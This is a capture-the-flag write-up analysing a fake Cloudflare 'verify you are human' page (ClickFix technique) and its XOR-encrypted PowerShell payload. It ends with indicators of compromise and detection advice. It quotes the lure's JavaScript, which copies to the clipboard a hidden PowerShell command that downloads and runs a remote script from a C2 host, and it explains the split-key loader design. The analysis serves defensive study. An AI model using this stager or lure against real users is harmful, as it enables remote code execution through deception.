# Click Bait (100)

**Event:** TCS HackQuest Season 11
**Category:** Malware analysis / social engineering (ClickFix)
**Flag:** `HQ11{cf6429be1bb21e6248d16ba65c821456}`

## Challenge description

She thought she was completing a routine browser check. Three keystrokes later everything appeared normal, but hours later her account was acting without her knowledge. The site is gone, but a copy remains. Trace her actions, uncover what the fake verification really did, and recover what the attacker left behind.

![Click Bait challenge card on the dashboard](screenshots/01-challenge-card.png)

## Provided files

- `index.html` — the mirrored fake "Cloudflare" page
- `style.css` — the page stylesheet
- `Verification_Tool.ps1` — the captured PowerShell payload (final execution removed)
- `note.txt` — the analyst's case log

All analysis was static — read in a text editor and decoded in CyberChef, never executed. Everything was done inside an isolated Kali Linux VM.

## Background: ClickFix

ClickFix is a social-engineering technique. A fake CAPTCHA or browser check tricks the victim into copying a malicious command and running it themselves, usually through the Windows Run dialog (Win+R). Because the user performs the action by hand, no exploit is needed and many browser and download protections never trigger.

## Approach

**Step 1: Open the lure (`index.html`).** A fake Cloudflare "Just a moment..." page with a "Verify you are human" checkbox that obviously verifies nothing.

![The fake Cloudflare verification page, before the checkbox is clicked](screenshots/02-lure-page.png)

Clicking it writes a PowerShell command straight to the clipboard and swaps the page to three "verification steps": **Win+R**, **Ctrl+V**, **Enter**.

![After the click — Win+R, Ctrl+V, Enter instructions](screenshots/03-lure-instructions.png)

The click handler, in the page source:

```javascript
const stager = 'powershell -w hidden -Command "iex (Invoke-RestMethod -Uri \'http://update-browser-cdn.xyz/Verification_Tool.ps1\')"';
navigator.clipboard.writeText(stager)
```

So the stager runs PowerShell in a hidden window, pulls the real payload down, and runs it in memory with `iex`.

**Step 2: Read the payload (`Verification_Tool.ps1`).** It:

1. Shows a fake "Installing Root Certificates..." progress bar as cover.
2. Defines a function `b7_x` that base64-decodes data and XORs it with a repeating key.
3. Stores an encrypted blob in `$encData`.
4. Builds the XOR key from **two** halves — a hardcoded one (`$s6f = "ZGRjZA=="`) and a second one fetched at runtime from `http://update-browser-cdn.xyz/style.css` via the regex `x-content-hash:\s*([a-zA-Z0-9+/=]+)`.

![Verification_Tool.ps1 — the encrypted blob ($encData) and the hardcoded key half ($s6f)](screenshots/04-script-encdata-s6f.png)

![Same script — the key-building logic, $s6f highlighted](screenshots/05-script-s6f-highlighted.png)

Splitting the key like this means neither the script nor the C2 file alone is enough to decrypt the payload — you need both.

**Step 3: Recover the second key half.** It was sitting in a comment on the first line of the mirrored `style.css`:

```
/* x-content-hash: NGJkYg== */
```

![style.css — the x-content-hash comment on line 1](screenshots/06-style-css-hash.png)

Both halves are base64. Decoded them in CyberChef with **From Base64**:

![ZGRjZA== (from the script) decodes to ddcd](screenshots/07-cyberchef-ddcd.png)

![NGJkYg== (from style.css) decodes to 4bdb](screenshots/08-cyberchef-4bdb.png)

**Full key:** `ddcd4bdb`

**Step 4: Decrypt the blob.** Recipe in CyberChef: **From Base64** → **XOR** with key `ddcd4bdb` (UTF8, Standard scheme), run against the `$encData` string from the script — reproducing what `b7_x` does, without actually running it.

![CyberChef recipe: From Base64 then XOR with ddcd4bdb — decrypted output contains the flag](screenshots/09-cyberchef-xor.png)

Cross-checked in Python:

```python
import base64

enc = "MxYKEFFPNBALAxEBRxFETyUHFw1CCxAbREYwHUcWAQ9EMgYWXQQNAQUQCgtaQERPNxACEEERREBVVFNBFCELDxQIBhBRQERPNAERB1EMECELCRMIURYBQlVUU25nFgUQEEkwCFEHFEJJNwYHWwwAEURWaW4XQjIHFg0FDVcDEAsLCkMHWw8UDgEQBkoUOwsXFkQFCFUFXmhuLDJVBRkHBFJQUV1WB1UABlZSAQJQUFoAVVUGVVRRAVxWUlABVBlo"
key = (base64.b64decode("ZGRjZA==") + base64.b64decode("NGJkYg==")).decode()  # ddcd4bdb

data = base64.b64decode(enc)
print(bytes(b ^ ord(key[i % len(key)]) for i, b in enumerate(data)).decode())
```

Decrypted output was just the cover story's progress bar plus the flag:

```
Write-Progress -Activity "System Verification" -Status "100% Complete" -PercentComplete 100
Start-Sleep -Seconds 2

# Verification complete. Your flag:

HQ11{cf6429be1bb21e6248d16ba65c821456}
```

![Decrypted payload, flag highlighted](screenshots/10-decrypted-flag.png)

## Flag

`HQ11{cf6429be1bb21e6248d16ba65c821456}`

## Attack chain summary

1. Victim lands on a fake Cloudflare check page.
2. Clicking the checkbox silently copies a PowerShell one-liner to the clipboard.
3. The page tells the victim to press Win+R, Ctrl+V, Enter.
4. The hidden PowerShell downloads `Verification_Tool.ps1` and runs it in memory.
5. The script fetches `style.css` from the C2, extracts the key half, and decrypts the embedded payload.
6. The decrypted payload is run with `IEX`.

## Indicators of compromise

| Type | Value |
|------|-------|
| Domain | `update-browser-cdn.xyz` |
| URL | `http://update-browser-cdn.xyz/Verification_Tool.ps1` |
| URL | `http://update-browser-cdn.xyz/style.css` (key material in `x-content-hash` comment) |
| Behavior | Clipboard write on click; `powershell -w hidden` with `iex (Invoke-RestMethod ...)` |
| Crypto | Repeating-key XOR; key = `ddcd4bdb` |

## Detection and mitigation ideas

- Monitor for `powershell.exe` launched with `-w hidden` / `-WindowStyle Hidden` combined with `iex`, `Invoke-Expression`, `Invoke-RestMethod`, or `Invoke-WebRequest`, especially when the parent process is `explorer.exe` right after a Run-dialog use.
- Check the `RunMRU` registry key for commands entered through Win+R.
- Enable PowerShell Script Block Logging and Constrained Language Mode where possible.
- Block newly registered or uncategorized domains at the proxy or DNS layer.
- Train users: a legitimate CAPTCHA never asks you to paste anything into the Run dialog or a terminal.

## Tools used

A text editor (Mousepad), CyberChef, Python (for cross-checking), on an isolated Kali Linux VM.
